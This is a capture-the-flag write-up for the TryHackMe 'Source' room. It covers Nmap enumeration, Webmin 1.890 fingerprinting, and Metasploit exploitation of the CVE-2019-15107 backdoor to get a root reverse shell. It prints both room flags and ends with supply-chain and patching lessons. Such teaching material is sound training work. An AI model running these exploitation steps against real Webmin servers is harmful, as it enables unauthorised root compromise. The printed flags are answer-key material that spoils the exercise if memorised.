---
layout: default
title: "TryHackMe Source Writeup: Webmin Backdoor and CVE-2019-15107"
description: "A Linux exploitation walkthrough for TryHackMe Source, covering Nmap enumeration, Webmin 1.890 fingerprinting, the password_change.cgi backdoor, Metasploit exploitation, and root-level flag retrieval."
permalink: /writeups/source/
date: 2026-12-31
author: Arpit Kumar
tags:
  - TryHackMe
  - Source
  - Linux
  - Network Enumeration
  - Webmin
  - CVE-2019-15107
  - Supply Chain Security
  - Remote Code Execution
  - Metasploit
  - Cybersecurity
---

# TryHackMe — Source Writeup

**Room:** [Source](https://tryhackme.com/room/source)  
**Platform:** TryHackMe  
**Difficulty:** Easy  
**Operating System:** Linux  
**Author:** Arpit Kumar

**Topics Covered:** Nmap, service fingerprinting, Webmin, CVE-2019-15107, supply-chain compromise, unauthenticated remote code execution, Metasploit, and root-level access.

> **Spoiler Warning:** This walkthrough contains the attack path and both room flags. Try the room independently before following the steps.

---

## 1. Room Overview

Source is a Linux boot-to-root room built around a vulnerable Webmin installation. The target exposes Webmin on TCP port `10000`, and service fingerprinting identifies **MiniServ 1.890**. This release is associated with a backdoor in Webmin's password-change functionality.

The vulnerability is commonly tracked as **CVE-2019-15107**. The vulnerable `password_change.cgi` handler allows command execution through improperly handled input. The backdoored release makes it possible to execute commands without first authenticating to the Webmin interface.

The important detail is that the compromise involved the software supply chain: malicious code was inserted into the Webmin source/build process and appeared in affected downloads. Rapid7's Metasploit documentation notes that Webmin 1.890 is exploitable with the default installation, while later affected releases had additional configuration requirements.

### Attack Path Overview

```text
Deploy the TryHackMe target
        |
        v
Nmap discovers SSH (22) and Webmin (10000)
        |
        v
Service fingerprint identifies MiniServ 1.890
        |
        v
Research the Webmin password_change.cgi backdoor
        |
        v
Identify CVE-2019-15107 / Webmin backdoor module
        |
        v
Configure exploit/linux/http/webmin_backdoor
        |
        v
Receive a command shell from the target
        |
        v
Verify the shell is already running as root
        |
        +----------------------+
        |                      |
        v                      v
Read /home/dark/user.txt   Read /root/root.txt
        |                      |
        v                      v
User flag                 Root flag
```

---

## 2. Lab Setup and Target Information

Start the TryHackMe AttackBox or connect to the TryHackMe VPN, then deploy the Source lab machine.

Set the target IP assigned by your own room session:

```bash
export TARGET=YOUR_TARGET_IP
```

If you are connected through the VPN, identify the local interface/address that can reach the target. One useful check is:

```bash
ip route get "$TARGET"
```

Use the source address shown by that command as the Metasploit `LHOST`. Do not copy an IP address from another walkthrough because TryHackMe assigns target and VPN addresses dynamically.

---

## 3. Reconnaissance — Nmap

I would begin with a full TCP port scan to identify the exposed services:

```bash
nmap -Pn -p- -T4 --min-rate 1000 -oN all-ports.txt "$TARGET"
```

After identifying the open ports, run a focused service and default-script scan:

```bash
nmap -Pn -sC -sV -p22,10000 -oN services.txt "$TARGET"
```

### Relevant Services

The Source target is expected to expose these services:

| Port | Service | Finding |
|---|---|---|
| `22/tcp` | SSH | OpenSSH on the target; no credentials are provided at the start |
| `10000/tcp` | HTTP over TLS | MiniServ 1.890 (Webmin HTTP server) |

The key finding is the service version on port `10000`. Rather than guessing credentials or spending time on unrelated directories, I would investigate the identified Webmin version and its known security history.

---

## 4. Webmin Enumeration

Webmin commonly uses HTTPS on port `10000`. I would inspect the response headers and open the service in a browser:

```bash
curl -kI "https://$TARGET:10000/"
```

Browse to:

```text
https://YOUR_TARGET_IP:10000/
```

The browser may display a certificate warning because the lab service uses a self-signed certificate. That warning is expected in this lab; it does not make the service safe or vulnerable by itself.

The Nmap fingerprint `MiniServ 1.890 (Webmin httpd)` is the useful lead. I would record the product and version before searching for a matching vulnerability.

---

## 5. Vulnerability Research — Webmin Backdoor

The room is based on the Webmin password-change backdoor associated with **CVE-2019-15107**. The vulnerable functionality is in `password_change.cgi`; improperly handled input can reach an operating-system command context.

Rapid7 documents the Metasploit module `exploit/linux/http/webmin_backdoor` and explains the affected release history:

- Webmin versions `1.890` through `1.920` were affected by the backdoor in the relevant downloads.
- The malicious code was inserted into the source/build process on separate occasions.
- Webmin `1.890` is exploitable in the default installation; later affected releases require the expired-password-change feature to be enabled.

I confirmed the matching exploit in Metasploit rather than selecting an unrelated Webmin module:

```text
msfconsole
search webmin_backdoor
```

The module used for this room is:

```text
exploit/linux/http/webmin_backdoor
```

---

## 6. Exploitation — Unauthenticated Remote Command Execution

Start Metasploit and load the Webmin backdoor module:

```text
msfconsole -q
search webmin_backdoor
use exploit/linux/http/webmin_backdoor
show options
```

Configure the target and callback settings. Replace the placeholders with the values from your own lab session:

```text
set RHOSTS YOUR_TARGET_IP
set RPORT 10000
set SSL true
set LHOST YOUR_ATTACKBOX_OR_VPN_IP
set LPORT 4444
```

Check the configuration before running the module:

```text
show options
check
```

If the module identifies the target as vulnerable, launch the exploit:

```text
run
```

The module uses the vulnerable Webmin password-change handler to execute a command payload and connect back to the listener. A successful run should report that a command-shell session has opened.

> **Important:** Webmin normally runs with root privileges on this target. The resulting shell is therefore expected to have root-level privileges. This room does not require a separate local privilege-escalation step after a successful exploit.

---

## 7. Shell Access and Privilege Verification

Interact with the session reported by Metasploit. If the session number is `1`, for example:

```text
sessions
sessions -i 1
```

Verify the identity immediately:

```bash
whoami
id
```

The expected result is a root identity (`uid=0(root)`). This is the important confirmation: the exploit has provided a privileged shell directly, so continuing to search for SUID binaries or another escalation path is unnecessary for this room.

For a more usable interactive terminal, try:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

If Python 3 is unavailable, check whether `python` is installed or continue with the shell already provided by Metasploit.

---

## 8. Retrieving the Flags

Once root access is confirmed, read the two flag files from their locations on the target.

### User Flag

```bash
cat /home/dark/user.txt
```

```text
THM{SUPPLY_CHAIN_COMPROMISE}
```

### Root Flag

```bash
cat /root/root.txt
```

```text
THM{UPDATE_YOUR_INSTALL}
```

Enter the flags exactly as shown, including the `THM{...}` wrapper and capitalization.

---

## 9. Final Results

| Stage | Technique | Result |
|---|---|---|
| Reconnaissance | Nmap | Identified SSH and Webmin on port `10000` |
| Service identification | Version fingerprinting | Found MiniServ `1.890` |
| Vulnerability research | CVE and exploit research | Matched the Webmin password-change backdoor |
| Exploitation | Metasploit `webmin_backdoor` | Obtained a command shell |
| Privilege verification | `whoami` and `id` | Confirmed root-level access |
| User flag | `/home/dark/user.txt` | `THM{SUPPLY_CHAIN_COMPROMISE}` |
| Root flag | `/root/root.txt` | `THM{UPDATE_YOUR_INSTALL}` |

### Attack Chain Summary

```text
Nmap scan
  -> TCP/22 and TCP/10000 discovered
  -> MiniServ 1.890 identified
  -> Webmin backdoor researched
  -> exploit/linux/http/webmin_backdoor selected
  -> SSL enabled and target/callback configured
  -> command shell opened
  -> uid=0(root) verified
  -> /home/dark/user.txt retrieved
  -> /root/root.txt retrieved
```

---

## 10. Key Takeaways and Defensive Lessons

### 10.1 Software Supply-Chain Security

The room demonstrates that a trusted software distribution channel can become a security risk when an upstream source or build process is compromised.

**Defensive recommendations:**

- Obtain administrative software from verified vendor channels.
- Verify package signatures and checksums before installation.
- Protect source repositories, build systems, release credentials, and signing keys.
- Use reproducible builds and maintain provenance for released artifacts where possible.

### 10.2 Patch and Version Management

The exposed Webmin version is old and affected by a known remote command-execution issue.

**Defensive recommendations:**

- Upgrade vulnerable Webmin installations to a vendor-fixed release; version `1.930` addressed this historical issue, but production systems should run a currently supported release.
- Maintain an inventory of exposed management interfaces and their versions.
- Monitor vendor advisories and apply security updates promptly.

### 10.3 Management Interface Exposure

A system-configuration interface should not be unnecessarily reachable from untrusted networks.

**Defensive recommendations:**

- Restrict TCP port `10000` to trusted management networks or VPN clients.
- Apply network access controls and multi-factor authentication where supported.
- Monitor authentication and administrative endpoint activity.
- Disable unused services and management features.

### 10.4 Detection and Monitoring

Unexpected command execution by a Webmin process can be a strong compromise indicator.

**Defensive recommendations:**

- Review Webmin and system logs for unusual password-change requests.
- Monitor unexpected child processes spawned by the Webmin service.
- Alert on unusual outbound connections from management servers.
- Investigate unexpected Perl command execution and newly created processes or files.

---

## 11. What I Practiced

- Full TCP port scanning with Nmap
- Service and version enumeration
- HTTPS service inspection
- Webmin version fingerprinting
- Vulnerability research using CVE and exploit references
- Metasploit module selection and configuration
- Understanding an unauthenticated remote command-execution path
- Verifying effective privileges after obtaining a shell
- Locating and retrieving Linux CTF flag files
- Reviewing supply-chain security and management-interface hardening

---

## 12. Conclusion

Source shows how a vulnerable system-management application can turn a software supply-chain compromise into a full host compromise. The key was not a weak SSH password or a complicated local privilege-escalation chain; it was identifying the Webmin version, matching it to the known backdoor, and confirming the privileges of the resulting shell.

The main lesson is to treat software provenance, patch management, and exposure of administrative interfaces as part of the same security boundary. A trusted product is only as trustworthy as the code and build process behind the version that is installed.

---

## 13. References and Further Reading

- [TryHackMe — Source](https://tryhackme.com/room/source)
- [Rapid7 — Webmin password_change.cgi Backdoor Metasploit Module](https://www.rapid7.com/db/modules/exploit/linux/http/webmin_backdoor/)
- [Rapid7 — Metasploit module documentation](https://github.com/rapid7/metasploit-framework/blob/master/documentation/modules/exploit/linux/http/webmin_backdoor.md)
- [NVD — CVE-2019-15107](https://nvd.nist.gov/vuln/detail/CVE-2019-15107)
- [Tenable — CVE-2019-15107 Webmin RCE advisory](https://www.tenable.com/blog/cve-2019-15107-exploit-modules-available-for-remote-command-execution-vulnerability-in-webmin)

---

**Written by Arpit Kumar**  
Cybersecurity | TryHackMe | CTFs | Linux | Networking | Web Security | Ethical Hacking

[GitHub](https://github.com/arpitkumar28) | [TryHackMe Writeups Repository](https://github.com/arpitkumar28/TryHackMe)

*This walkthrough is for educational purposes and documents activity in an authorized TryHackMe lab. Do not use these techniques against systems without explicit permission.*
